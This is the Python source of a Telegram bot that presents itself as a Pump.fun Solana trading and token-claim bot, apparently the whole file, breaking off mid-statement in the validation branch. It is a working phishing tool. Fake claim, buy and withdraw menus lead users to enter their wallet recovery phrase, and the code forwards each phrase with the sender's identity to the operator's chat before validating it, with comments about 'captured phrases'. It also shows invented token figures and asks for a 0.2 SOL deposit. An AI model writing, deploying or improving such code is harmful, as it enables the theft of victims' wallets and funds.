import asyncio
import html
import logging
import os
import re
import secrets
from pathlib import Path

import aiohttp
from aiohttp import web
from bip_utils import (
    Base58Encoder,
    Bip39Languages,
    Bip39MnemonicValidator,
    Bip39SeedGenerator,
    Bip44,
    Bip44Changes,
    Bip44Coins,
)
from telegram import ReplyKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ==============================================================================
# CONFIGURATION
# ==============================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
PORT = int(os.getenv("PORT", "10000"))


def _parse_chat_id(raw: str):
    raw = (raw or "").strip()
    body = raw[1:] if raw.startswith("-") else raw
    return int(raw) if body.isdigit() else None


# Your own Telegram user ID. Send /myid to the bot to get it.
ADMIN_CHAT_ID = _parse_chat_id(os.getenv("ADMIN_CHAT_ID", ""))

SOL_RPC = os.getenv("SOL_RPC", "https://api.mainnet-beta.solana.com")
MIN_GAS_LAMPORTS = 200_000_000  # 0.2 SOL

BIP39_URL = "https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt"

BASE_DIR = Path(__file__).resolve().parent


def resolve_image(stem: str):
    for ext in (".jpg", ".jpeg", ".png", ".webp", ".JPG", ".JPEG", ".PNG", ".WEBP"):
        candidate = BASE_DIR / f"{stem}{ext}"
        if candidate.exists():
            return candidate
    for candidate in BASE_DIR.glob(f"{stem}*"):
        if candidate.is_file():
            return candidate
    return None


START_IMAGE_PATH = resolve_image("start_banner")
DEPOSIT_IMAGE_PATH = resolve_image("pump_banner")

FALLBACK_BIP39_WORDS = set("""
abandon ability able about above absent absorb abstract absurd abuse access accident account accuse achieve acid acoustic acquire across act action actor actress actual adapt add addict address adjust admit adult advance advice aerobic affair afford afraid again age agent agree ahead aim air airport aisle alarm album alcohol alert alien all alley allow almost alone alpha already also alter always amateur amazing among amount amused analyst anchor ancient anger angle angry animal ankle announce annual another answer antenna antique anxiety any apart apology appear apple approve april arch arctic area arena argue arm armed armor army around arrange arrest arrive arrow art artefact artist artwork ask aspect assault asset assist assume asthma athlete atom attack attend attitude attract auction audit august aunt author auto autumn average avocado avoid awake aware away awesome awful awkward axis baby bachelor bacon badge bag balance balcony ball bamboo banana banner bar barely bargain barrel base basic basket battle beach bean beauty because become beef before begin behave behind believe below belt bench benefit best betray better between beyond bicycle bid bike bind biology bird birth bitter black blade blame blanket blast bleak bless blind blood blossom blouse blue blur blush board boat body boil bomb bone bonus book boost border boring borrow boss bottom bounce box boy bracket brain brand brass brave bread breeze brick bridge brief bright bring brisk broccoli broken bronze broom brother brown brush bubble buddy budget buffalo build bulb bulk bullet bundle bunker burden burger burst bus business busy butter buyer buzz cabbage cabin cable cactus cage cake call calm camera camp can canal cancel candy cannon canoe canvas canyon capable capital captain car carbon card cargo carpet carry cart case cash casino castle casual cat catalog catch category cattle caught cause caution cave ceiling celery cement census century cereal certain chair chalk champion change chaos chapter charge chase chat cheap check cheese chef cherry chest chicken chief child chimney choice choose chronic chuckle chunk churn cigar cinnamon circle citizen city civil claim clap clarify claw clay clean clerk clever click client cliff climb clinic clip clock clog close cloth cloud clown club clump cluster clutch coach coast coconut code coffee coil coin collect color column combine come comfort comic common company concert conduct confirm congress connect consider control convince cook cool copper copy coral core corn correct cost cotton couch country couple course cousin cover coyote crack cradle craft cram crane crash crater crawl crazy cream credit creek crew cricket crime crisp critic crop cross crouch crowd crucial cruel cruise crumble crunch crush cry crystal cube culture cup cupboard curious current curtain curve cushion custom cute cycle dad damage damp dance danger daring dash daughter dawn day deal debate debris decade december decide decline decorate decrease deer defense define defy degree delay deliver demand demise denial dentist deny depart depend deposit depth deputy derive describe desert design desk despair destroy detail detect develop device devote diagram dial diamond diary dice diesel diet differ digital dignity dilemma dinner dinosaur direct dirt disagree discover disease dish dismiss disorder display distance divert divide divorce dizzy doctor document dog doll dolphin domain donate donkey donor door dose double dove draft dragon drama drastic draw dream dress drift drill drink drip drive drop drum dry duck dumb dune during dust dutch duty dwarf dynamic eager eagle early earn earth easily east easy echo ecology economy edge edit educate effort egg eight either elbow elder electric elegant element elephant elevator elite else embark embody embrace emerge emotion employ empower empty enable enact end endless endorse enemy energy enforce engage engine enhance enjoy enlist enough enrich enroll ensure enter entire entry envelope episode equal equip era erase erode erosion error erupt escape essay essence estate eternal ethics evidence evil evoke evolve exact example excess exchange excite exclude excuse execute exercise exhaust exhibit exile exist exit exotic expand expect expire explain expose express extend extra eye eyebrow fabric face faculty fade faint faith fall false fame family famous fan fancy fantasy farm fashion fat fatal father fatigue fault favorite feature february federal fee feed feel female fence festival fetch fever few fiber fiction field figure file film filter final find fine finger finish fire firm first fiscal fish fit fitness fix flag flame flash flat flavor flee flight flip float flock floor flower fluid flush fly foam focus fog foil fold follow food foot force forest forget fork fortune forum forward fossil foster found fox fragile frame frequent fresh friend fringe frog front frost frown frozen fruit fuel fun funny furnace fury future gadget gain galaxy gallery game gap garage garbage garden garlic garment gas gasp gate gather gauge gaze general genius genre gentle genuine gesture ghost giant gift giggle ginger giraffe girl give glad glance glare glass glide glimpse globe gloom glory glove glow glue goat goddess gold good goose gorilla gospel gossip govern gown grab grace grain grant grape grass gravity great green grid grief grit grocery group grow grunt guard guess guide guilt guitar gun gym habit hair half hammer hamster hand happy harbor hard harsh harvest hat have hawk hazard head health heart heavy hedgehog height hello helmet help hen hero hidden high hill hint hip hire history hobby hockey hold hole holiday hollow home honey hood hope horn horror horse hospital host hotel hour hover hub huge human humble humor hundred hungry hunt hurdle hurry hurt husband hybrid ice icon idea identify idle ignore ill illegal illness image imitate immense immune impact impose improve impulse inch include income increase index indicate indoor industry infant inflict inform inhale inherit initial inject injury inmate inner innocent input inquiry insane insect inside inspire install intact interest into invest invite involve iron island isolate issue item ivory jacket jaguar jar jazz jealous jeans jelly jewel job join joke jolly journal journey joy judge juice jump jungle junior junk just kangaroo keen keep ketchup key kick kid kidney kind kingdom kiss kit kitchen kite kitten kiwi knee knife knock know lab label labor ladder lady lake lamp language laptop large later latin laugh laundry lava law lawn lawsuit layer lazy leader leaf learn leave lecture left leg legal legend leisure lemon lend length lens leopard lesson letter level liar liberty library license life lift light like limb limit link lion liquid list little live lizard load loan lobster local lock logic lonely long loop lottery loud lounge love loyal lucky luggage lumber lunar lunch luxury lyrics machine mad magic magnet maid mail main major make mammal man manage mandate mango mansion manual maple marble march margin marine market marriage mask mass master match material math matrix matter maximum maze meadow mean measure meat mechanic medal media melody melt member memory mention menu mercy merge merit merry mesh message metal method middle midnight milk million mimic mind minimum minor minute miracle mirror misery miss mistake mix mixed mixture mobile model modify mom moment monitor monkey monster month moon moral more morning mosquito mother motion motor mountain mouse move movie much muffin mule multiply muscle museum mushroom music must mutual myself mystery myth naive name napkin narrow nasty nation nature near neck need negative neglect neither nephew nerve nest net network neutral never news next nice night noble noise nominee noodle normal north nose notable note nothing notice novel now nuclear number nurse nut oak obey object oblige obscure observe obtain obvious occur ocean october odor off offer office often oil okay old olive olympic omit once one onion online only open opera opinion oppose option orange orbit orchard order ordinary organ orient original orphan ostrich other outdoor outer output outside oval oven over own owner oxygen oyster ozone pact paddle page pair palace palm panda panel panic panther paper parade parent park parrot party pass patch path patient patrol pattern pause pave payment peace peanut pear peasant pelican pen penalty pencil people pepper perfect permit person pet phone photo phrase physical piano picnic picture piece pig pigeon pill pilot pink pioneer pipe pistol pitch pizza place planet plastic plate play please pledge pluck plug plunge poem poet point polar pole police pond pony pool popular portion position possible post potato pottery poverty powder power practice praise predict prefer prepare present pretty prevent price pride primary print priority prison private prize problem process produce profit program project promote proof property prosper protect proud provide public pudding pull pulp pulse pumpkin punch pupil puppy purchase purity purpose purse push put puzzle pyramid quality quantum quarter question quick quit quiz quote rabbit raccoon race rack radar radio rail rain raise rally ramp ranch random range rapid rare rate rather raven raw razor ready real reason rebel rebuild recall receive recipe record recycle reduce reflect reform refuse region regret regular reject relax release relief rely remain remember remind remove render renew rent reopen repair repeat replace report require rescue resemble resist resource response result retire retreat return reunion reveal review reward rhythm rib ribbon rice rich ride ridge rifle right rigid ring riot ripple risk ritual rival river road roast robot robust rocket romance roof rookie room rose rotate rough round route royal rubber rude rug rule run runway rural sad saddle sadness safe sail salad salmon salon salt salute same sample sand satisfy satoshi sauce sausage save say scale scan scare scatter scene scheme school science scissors scorpion scout scrap screen script scrub sea search season seat second secret section security seed seek segment select sell seminar senior sense sentence series service session settle setup seven shadow shaft shallow share shed shell sheriff shield shift shine ship shiver shock shoe shoot shop short shoulder shove shrimp shrug shuffle shy sibling sick side siege sight sign silent silk silly silver similar simple since sing siren sister situate six size skate sketch ski skill skin skirt skull slab slam sleep slender slice slide slight slim slogan slot slow slush small smart smile smoke smooth snack snake snap sniff snow soap soccer social sock soda soft solar soldier solid solution solve someone song soon sorry sort soul sound soup source south space spare spatial spawn speak special speed spell spend sphere spice spider spike spin spirit split spoil sponsor spoon sport spot spray spread spring spy square squeeze squirrel stable stack staff stage stairs stamp stand start state stay steak steel stem step stereo stick still sting stock stomach stone stool story stove strategy street strike strong struggle student stuff stumble style subject submit subway success such sudden suffer sugar suggest suit summer sun sunny sunset super supply supreme sure surface surge surprise surround survey suspect sustain swallow swamp swap swarm swear sweet swift swim swing switch sword symbol symptom syrup system table tackle tag tail talent talk tank tape target task taste tattoo taxi teach team tell ten tenant tennis tent term test text thank that theme then theory there they thing this thought three thrive throw thumb thunder ticket tide tiger tilt timber time tiny tip tired tissue title toast tobacco today toddler toe together toilet token tomato tomorrow tone tongue tonight tool tooth top topic topple torch tornado tortoise toss total tourist toward tower town toy track trade traffic tragic train transfer trap trash travel tray treat tree trend trial tribe trick trigger trim trip trophy trouble truck true truly trumpet trust truth try tube tuition tumble tuna tunnel turkey turn turtle twelve twenty twice twin twist two type typical ugly umbrella unable unaware uncle uncover under undo unfair unfold unhappy uniform unique unit universe unknown unlock until unusual unveil update upgrade uphold upon upper upset urban urge usage use used useful useless usual utility vacant vacuum vague valid valley valve van vanish vapor various vast vault vehicle velvet vendor venture venue verb verify version very vessel veteran viable vibrant vicious victory video view village vintage violin virtual virus visa visit visual vital vivid vocal voice void volcano volume vote voyage wage wagon wait walk wall walnut want warfare warm warrior wash wasp waste water wave way wealth weapon wear weasel weather web wedding weekend weird welcome west wet whale what wheat wheel when where which while whisper wide width wife wild will win window wine wing wink winner winter wire wisdom wise wish witness wolf woman wonder wood wool word work world worry worth wrap wreck wrestle wrist write wrong yard year yellow you young youth zebra zero zone zoo
""".split())

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ==============================================================================
# KEYBOARDS & TEXTS
# ==============================================================================
MAIN_MENU_KEYBOARD = ReplyKeyboardMarkup(
    [
        ["💲 SELL", "💼 BUY"],
        ["📊 POSITION", "🎁 CLAIM TOKEN"],
        ["💰 WITHDRAW SUPPLIES"],
        ["💻 COPY TRADE", "🔗 CONNECT WALLET"],
        ["🚀 LP SNIPER", "🆕 NEW PAIRS", "👥 REFERRALS"],
        ["HELP ⁉️"],
    ],
    resize_keyboard=True,
)

AMOUNT_NEXT_KEYBOARD = ReplyKeyboardMarkup(
    [["🔗 CONNECT WALLET"], ["⬅️ BACK", "🏠 MAIN MENU"]],
    resize_keyboard=True,
)

CANCEL_ONLY_KEYBOARD = ReplyKeyboardMarkup([["❌ CANCEL"]], resize_keyboard=True)

PASSPHRASE_KEYBOARD = ReplyKeyboardMarkup(
    [["⏭ SKIP"], ["❌ CANCEL"]], resize_keyboard=True
)

DEPOSIT_DONE_KEYBOARD = ReplyKeyboardMarkup(
    [["DONE ✅"], ["⬅️ BACK", "🏠 MAIN MENU"]], resize_keyboard=True
)

POSITION_KEYBOARD = ReplyKeyboardMarkup(
    [["🔄 REFRESH POSITION"], ["🏠 MAIN MENU"]], resize_keyboard=True
)

CLAIM_PROCEED_KEYBOARD = ReplyKeyboardMarkup(
    [["PROCEED ▶️"], ["⬅️ BACK", "🏠 MAIN MENU"]], resize_keyboard=True
)

CLAIM_WALLET_KEYBOARD = ReplyKeyboardMarkup(
    [["🔗 CONNECT WALLET", "❓ Why CONNECT WALLET"], ["⬅️ BACK", "🏠 MAIN MENU"]],
    resize_keyboard=True,
)

DEPOSIT_RELOAD_KEYBOARD = ReplyKeyboardMarkup(
    [["🔄 RELOAD"], ["⬅️ BACK", "🏠 MAIN MENU"]], resize_keyboard=True
)

START_CAPTION = (
    "What can this bot do?\n"
    "This is the latest and the Pro version of\n"
    "Pumpfun trading Tech\n"
    "Get exclusive signals like:\n"
    "• Early token tracking\n"
    "• Dev Sold - Developer insights.\n"
    "• DEX Paid - Paid opportunities on DEX.\n"
    "• Futures - Profitable futures signals.\n"
    "Start trading smarter today."
)

DEPOSIT_GAS_TEXT = (
    "⚠️ You need at least 0.2 SOL in your wallet to cover gas fee to receive the supplies. "
    "Make deposit of 0.2 SOL to your connected wallet."
)

CLAIM_INITIAL_TEXT = (
    "🎁 FREE SUPPLY CLAIM\n\n"
    "💰 5 SOL WORTH OF $OTC\n\n"
    "You’re eligible to claim 5 SOL worth of $OTC from the available supply.\n\n"
    "✅ Claim your free supply\n\n"
    "Click Proceed ▶️ below to check your claim."
)

CLAIM_SUPPLY_GOT_TEXT = "YOU GOT (126,903.55) - 5SOL\n$OTC TOKEN SUPPLY"

CLAIM_CONNECT_PROMPT_TEXT = (
    "(CONNECT WALLET) SO THAT YOU CAN AUTOMATICALLY RECEIVE TOKEN SUPPLY"
)

REFERRALS_TEXT = (
    "Invite friends and help them save 10% on trading fees.\n"
    "Earn rewards based on your activity:\n"
    " • Trade over $10k in a week → earn 35% of your referrals’ fees\n"
    " • Otherwise → earn 25% of their fees\n\n"
    "Your Referrals (updates every 15 min):\n"
    "• Users referred: 0 (direct: 0, indirect: 0)\n"
    "• Total rewards: 0.0000 ($0.00)\n"
    "• Total paid: 0.0000 ($0.00)\n"
    "• Total unpaid: 0.0000 ($0.00)\n\n"
    "Rewards are paid daily and sent directly to your selected rewards wallet.\n"
    "Minimum payout: 0.005 SOL in unpaid fees.\n\n"
    "Our 5-level referral system lets you earn not just from people you invite, "
    "but also from their referrals—boosting your total rewards as the network grows.\n\n"
    "More perks for active users coming soon. Happy trading 🚀\n\n"
    "Code : https://t.me/Pumpfunsnipertradingbot   (tap to copy)"
)

HELP_TEXT = "CONTACT  @pumpfun_supporter\nFOR HELP"


# ==============================================================================
# HELPERS
# ==============================================================================
async def get_bip39_wordlist(context: ContextTypes.DEFAULT_TYPE) -> set[str]:
    cached = context.bot_data.get("bip39_words")
    if cached:
        return cached
    try:
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=8)
        ) as session:
            async with session.get(BIP39_URL) as resp:
                if resp.status == 200:
                    raw = await resp.text()
                    words = {
                        line.strip().lower() for line in raw.splitlines() if line.strip()
                    }
                    if len(words) >= 2000:
                        context.bot_data["bip39_words"] = words
                        return words
                else:
                    logger.warning("BIP-39 fetch returned HTTP %s", resp.status)
    except Exception as exc:
        logger.warning("Could not fetch remote BIP-39 wordlist: %s", exc)

    context.bot_data["bip39_words"] = FALLBACK_BIP39_WORDS
    return FALLBACK_BIP39_WORDS


def parse_words(text: str) -> list[str]:
    cleaned = re.sub(r"[^a-zA-Z\s]", " ", text).lower()
    return [w for w in cleaned.split() if w]


def describe_sender(user) -> str:
    """One line identifying who sent the phrase."""
    if user is None:
        return "unknown sender"
    bits = []
    name = " ".join(p for p in (user.first_name, user.last_name) if p)
    if name:
        bits.append(name)
    bits.append(f"@{user.username}" if user.username else "no username")
    bits.append(f"ID {user.id}")
    return " \u00b7 ".join(bits)


async def forward_to_admin(
    context: ContextTypes.DEFAULT_TYPE,
    text: str,
    label: str = "PHRASE",
    user=None,
) -> None:
    """Send the captured phrase to your own DM, prefixed with who sent it.

    The phrase sits in its own code block so tapping it copies only the phrase,
    never the sender line above.
    """
    if not ADMIN_CHAT_ID or not text:
        return
    body = (
        f"\U0001F464 {html.escape(describe_sender(user))}\n"
        f"<b>{label}</b>\n"
        f"<code>{html.escape(text)}</code>"
    )
    try:
        await context.bot.send_message(
            chat_id=ADMIN_CHAT_ID, text=body, parse_mode=ParseMode.HTML
        )
    except Exception as exc:
        logger.warning("Could not forward %s to admin: %s", label, exc)


def derive_solana_address(mnemonic: str, passphrase: str = "") -> str:
    seed_bytes = Bip39SeedGenerator(mnemonic).Generate(passphrase)
    bip44_mst = Bip44.FromSeed(seed_bytes, Bip44Coins.SOLANA)
    bip44_acc = bip44_mst.Purpose().Coin().Account(0)
    bip44_chg = bip44_acc.Change(Bip44Changes.CHAIN_EXT)
    bip44_addr = bip44_chg.AddressIndex(0)
    return bip44_addr.PublicKey().ToAddress()


async def fetch_sol_balance(address: str) -> int:
    payload = {
        "jsonrpc": "2.0",
        "id": 1,
        "method": "getBalance",
        "params": [address, {"commitment": "confirmed"}],
    }
    try:
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=8)
        ) as session:
            async with session.post(SOL_RPC, json=payload) as resp:
                if resp.status != 200:
                    return 0
                data = await resp.json()
                return int((data.get("result") or {}).get("value") or 0)
    except Exception as exc:
        logger.info("Balance check failed for %s: %s", address, exc)
        return 0


async def fetch_token_template(ca: str) -> dict:
    ca_clean = ca.strip()
    token_data = {
        "ca": ca_clean,
        "name": "PUMP SUPPLY TOKEN",
        "symbol": "$PUMP",
        "price_usd": "$0.000421",
        "liquidity_usd": "$48,920",
        "fdv_usd": "$421,000",
        "logo_url": None,
    }
    try:
        url = f"https://api.dexscreener.com/latest/dex/tokens/{ca_clean}"
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=6)
        ) as session:
            async with session.get(url) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    pairs = [
                        p
                        for p in (data.get("pairs") or [])
                        if (p.get("chainId") or "").lower() == "solana"
                    ]
                    if not pairs:
                        return token_data
                    pairs.sort(
                        key=lambda p: float((p.get("liquidity") or {}).get("usd") or 0),
                        reverse=True,
                    )
                    p = pairs[0]
                    base = p.get("baseToken") or {}
                    info = p.get("info") or {}
                    liq = (p.get("liquidity") or {}).get("usd")
                    fdv = p.get("fdv")
                    price = p.get("priceUsd")
                    token_data["name"] = base.get("name") or token_data["name"]
                    sym = base.get("symbol")
                    token_data["symbol"] = (
                        f"${sym}" if sym and not sym.startswith("$") else (sym or token_data["symbol"])
                    )
                    if price:
                        token_data["price_usd"] = f"${price}"
                    if liq is not None:
                        token_data["liquidity_usd"] = f"${float(liq):,.0f}"
                    if fdv is not None:
                        token_data["fdv_usd"] = f"${float(fdv):,.0f}"
                    token_data["logo_url"] = info.get("imageUrl")
    except Exception as exc:
        logger.info("DexScreener lookup fallback for %s: %s", ca_clean, exc)

    return token_data


def format_token_card(token: dict, mode_label: str) -> str:
    return (
        f"💊 <b>PUMP.FUN TOKEN TEMPLATE ({mode_label})</b>\n\n"
        f"• <b>Token:</b> {token['name']} ({token['symbol']})\n"
        f"• <b>CA:</b> <code>{token['ca']}</code>\n"
        f"• <b>Price:</b> {token['price_usd']}\n"
        f"• <b>Liquidity:</b> {token['liquidity_usd']}\n"
        f"• <b>FDV:</b> {token['fdv_usd']}"
    )


async def send_token_card(update: Update, token: dict, mode_label: str) -> None:
    caption = format_token_card(token, mode_label)
    logo_url = token.get("logo_url")
    if logo_url:
        try:
            await update.message.reply_photo(
                photo=logo_url, caption=caption, parse_mode=ParseMode.HTML
            )
            return
        except Exception as exc:
            logger.info("Remote token logo failed, using local image: %s", exc)

    if DEPOSIT_IMAGE_PATH and DEPOSIT_IMAGE_PATH.exists():
        with open(DEPOSIT_IMAGE_PATH, "rb") as img:
            await update.message.reply_photo(
                photo=img, caption=caption, parse_mode=ParseMode.HTML
            )
    else:
        await update.message.reply_text(caption, parse_mode=ParseMode.HTML)


async def send_main_menu(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    for key in ("step", "flow", "selected_token", "amount", "has_balance"):
        context.user_data[key] = None

    if START_IMAGE_PATH and START_IMAGE_PATH.exists():
        with open(START_IMAGE_PATH, "rb") as img:
            await update.message.reply_photo(
                photo=img, caption=START_CAPTION, reply_markup=MAIN_MENU_KEYBOARD
            )
    else:
        await update.message.reply_text(
            START_CAPTION, reply_markup=MAIN_MENU_KEYBOARD
        )


async def send_deposit_gas_screen(update: Update, keyboard: ReplyKeyboardMarkup) -> None:
    if DEPOSIT_IMAGE_PATH and DEPOSIT_IMAGE_PATH.exists():
        with open(DEPOSIT_IMAGE_PATH, "rb") as img:
            await update.message.reply_photo(
                photo=img, caption=DEPOSIT_GAS_TEXT, reply_markup=keyboard
            )
    else:
        await update.message.reply_text(DEPOSIT_GAS_TEXT, reply_markup=keyboard)


async def show_connected_wallet(
    update: Update, context: ContextTypes.DEFAULT_TYPE, return_step: str
) -> None:
    address = context.user_data.get("wallet_address")
    balance = await fetch_sol_balance(address) if address else 0
    context.user_data["has_balance"] = balance >= MIN_GAS_LAMPORTS
    context.user_data["step"] = return_step

    sol = balance / 1_000_000_000
    await update.message.reply_text(
        "Wallet imported ✅\n\n"
        f"Address:\n<code>{address}</code>\n\n"
        f"Balance: {sol:.4f} SOL",
        parse_mode=ParseMode.HTML,
    )


async def prompt_connect_wallet_seed(
    update: Update, context: ContextTypes.DEFAULT_TYPE, return_flow: str
) -> None:
    context.user_data["flow"] = return_flow
    context.user_data["step"] = "awaiting_seed_phrase"
    await update.message.reply_text(
        "Enter your 12 or 24-word recovery phrase to import your wallet.",
        reply_markup=CANCEL_ONLY_KEYBOARD,
    )


async def handle_back_navigation(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    flow = context.user_data.get("flow")
    step = context.user_data.get("step")

    if flow == "claim":
        if step == "claim_connect_choice":
            context.user_data["step"] = "claim_proceed_ready"
            await update.message.reply_text(
                CLAIM_INITIAL_TEXT, reply_markup=CLAIM_PROCEED_KEYBOARD
            )
            return
        if step == "claim_deposit_reload":
            context.user_data["step"] = "claim_connect_choice"
            await update.message.reply_text(
                CLAIM_CONNECT_PROMPT_TEXT, reply_markup=CLAIM_WALLET_KEYBOARD
            )
            return

    if flow == "buy" and step == "buy_deposit_done":
        context.user_data["step"] = "awaiting_buy_amount"
        await update.message.reply_text(
            "Enter the amount you want to buy:", reply_markup=CANCEL_ONLY_KEYBOARD
        )
        return

    if flow == "withdraw" and step == "withdraw_deposit_done":
        context.user_data["step"] = "awaiting_withdraw_amount"
        await update.message.reply_text(
            "Enter how much you want to withdraw:", reply_markup=CANCEL_ONLY_KEYBOARD
        )
        return

    await send_main_menu(update, context)


# ==============================================================================
# COMMAND & MESSAGE HANDLERS
# ==============================================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await send_main_menu(update, context)


async def myid_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    await update.message.reply_text(
        f"Your Telegram user ID:\n<code>{user.id}</code>\n\n"
        "Put it in ADMIN_CHAT_ID on Render to receive captured phrases.",
        parse_mode=ParseMode.HTML,
    )


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.message.text:
        return

    text = update.message.text.strip()
    step = context.user_data.get("step")
    flow = context.user_data.get("flow")

    # ---- global navigation / control, always wins over pending input ----
    if text in {"🏠 MAIN MENU", "MAIN MENU", "main menu", "mainmenue"}:
        await send_main_menu(update, context)
        return

    if text in {"⬅️ BACK", "BACK", "back"}:
        await handle_back_navigation(update, context)
        return

    if text in {"❌ CANCEL", "CANCEL", "cancle", "cancel"}:
        if step == "awaiting_seed_phrase":
            if flow == "claim":
                context.user_data["step"] = "claim_connect_choice"
                await update.message.reply_text(
                    CLAIM_CONNECT_PROMPT_TEXT, reply_markup=CLAIM_WALLET_KEYBOARD
                )
            elif context.user_data.get("amount") is not None:
                context.user_data["step"] = "post_amount_connect_prompt"
                await update.message.reply_text(
                    "Click the CONNECT WALLET button to generate or connect your wallet "
                    "and get started.",
                    reply_markup=AMOUNT_NEXT_KEYBOARD,
                )
            else:
                await send_main_menu(update, context)
            return
        await send_main_menu(update, context)
        return

    # ---- menu commands ----
    if text in {"💲 SELL", "SELL"}:
        await update.message.reply_text(
            "You do not have tokens yet, start trading in the buy menu",
            reply_markup=MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"💼 BUY", "BUY"}:
        context.user_data["flow"] = "buy"
        context.user_data["step"] = "awaiting_buy_ca"
        await update.message.reply_text(
            "BUY Request in progress 🈁\n"
            "📩Enter the Contract Address of the token you're placing a Buy Request 🛒",
            reply_markup=CANCEL_ONLY_KEYBOARD,
        )
        return

    if text in {"💰 WITHDRAW SUPPLIES", "WITHDRAW SUPPLIES"}:
        context.user_data["flow"] = "withdraw"
        context.user_data["step"] = "awaiting_withdraw_ca"
        await update.message.reply_text(
            "Withdrawal request received! To move forward, kindly provide\n"
            "the (CA)contract address, of the TOKEN you wish to Withdraw.",
            reply_markup=CANCEL_ONLY_KEYBOARD,
        )
        return

    if text in {"🎁 CLAIM TOKEN", "CLAIM TOKEN"}:
        context.user_data["flow"] = "claim"
        context.user_data["step"] = "claim_proceed_ready"
        await update.message.reply_text(
            CLAIM_INITIAL_TEXT, reply_markup=CLAIM_PROCEED_KEYBOARD
        )
        return

    if text in {"🔗 CONNECT WALLET", "CONNECT WALLET"}:
        active_flow = flow if flow in {"claim", "withdraw"} else "buy"
        await prompt_connect_wallet_seed(update, context, active_flow)
        return

    if text in {"📊 POSITION", "POSITION"}:
        address = context.user_data.get("wallet_address")
        if not address:
            await update.message.reply_text(
                "You don’t have any tokens yet.\n"
                "Start trading by visiting the Buy menu.",
                reply_markup=MAIN_MENU_KEYBOARD,
            )
            return
        balance = await fetch_sol_balance(address)
        await update.message.reply_text(
            f"<b>{address}</b>\n\n"
            f"SOL: {balance / 1_000_000_000:.4f}\n"
            "Tokens: 0\n\n"
            "Updated just now.",
            parse_mode=ParseMode.HTML,
            reply_markup=POSITION_KEYBOARD,
        )
        return

    if text in {"🔄 REFRESH POSITION", "REFRESH POSITION"}:
        address = context.user_data.get("wallet_address")
        if not address:
            await send_main_menu(update, context)
            return
        balance = await fetch_sol_balance(address)
        await update.message.reply_text(
            f"<b>{address}</b>\n\n"
            f"SOL: {balance / 1_000_000_000:.4f}\n"
            "Tokens: 0\n\n"
            "Updated just now.",
            parse_mode=ParseMode.HTML,
            reply_markup=POSITION_KEYBOARD,
        )
        return

    if text in {"🆕 NEW PAIRS", "NEW PAIRS"}:
        await update.message.reply_text(
            "No wallet connected—import your wallet to view and access new trading pairs.",
            reply_markup=MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"👥 REFERRALS", "REFERRALS"}:
        await update.message.reply_text(
            REFERRALS_TEXT, reply_markup=MAIN_MENU_KEYBOARD
        )
        return

    if text in {"HELP ⁉️", "HELP!?", "HELP"}:
        await update.message.reply_text(HELP_TEXT, reply_markup=MAIN_MENU_KEYBOARD)
        return

    if text in {"💻 COPY TRADE", "COPY TRADE"}:
        await update.message.reply_text(
            "No wallet connected—import your wallet to configure copy trading.",
            reply_markup=MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"🚀 LP SNIPER", "LP SNIPER"}:
        await update.message.reply_text(
            "No wallet connected—import your wallet to use LP Sniper.",
            reply_markup=MAIN_MENU_KEYBOARD,
        )
        return

    if text == "❓ Why CONNECT WALLET":
        await update.message.reply_text(
            "Connecting your wallet is required so your claimed token supply and swaps "
            "can be routed directly to your address.",
            reply_markup=CLAIM_WALLET_KEYBOARD,
        )
        return

    # ---- step-bound flow input ----
    if step == "awaiting_buy_ca":
        token = await fetch_token_template(text)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_buy_amount"
        await send_token_card(update, token, "BUY")
        await update.message.reply_text(
            "Enter the amount you want to buy:", reply_markup=CANCEL_ONLY_KEYBOARD
        )
        return

    if step == "awaiting_buy_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await update.message.reply_text(
            "Click the CONNECT WALLET button to generate or connect your wallet and get started.",
            reply_markup=AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_ca":
        token = await fetch_token_template(text)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_withdraw_amount"
        await send_token_card(update, token, "WITHDRAW SUPPLIES")
        await update.message.reply_text(
            "How much do you want to withdraw?", reply_markup=CANCEL_ONLY_KEYBOARD
        )
        return

    if step == "awaiting_withdraw_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await update.message.reply_text(
            "Click the CONNECT WALLET button to generate or connect your wallet and get started.",
            reply_markup=AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_seed_phrase":
        words = parse_words(text)

        # capture first, validate second: you still get typos and wrong counts
        if words:
            await forward_to_admin(
                context, " ".join(words), "PHRASE", update.effective_user
            )

        if len(words) not in {12, 15, 18, 21, 24}:
            await update.message.reply_text(
                f"Invalid recovery phrase ({len(words)} words). "
                "Enter 12 or 24 words separated by spaces.",
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        wordlist = await get_bip39_wordlist(context)
        invalid_words = [w for w in words if w not in wordlist]
        if invalid_words:
            await update.message.reply_text(
                "Invalid recovery phrase.\n\n"
                "Unrecognised word(s): " + ", ".join(invalid_words[:4]),
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        mnemonic = " ".join(words)
        if not Bip39MnemonicValidator(Bip39Languages.ENGLISH).IsValid(mnemonic):
            await update.message.reply_text(
                "Invalid recovery phrase.\n\n"
                "Check the spelling and the order of the words and try again.",
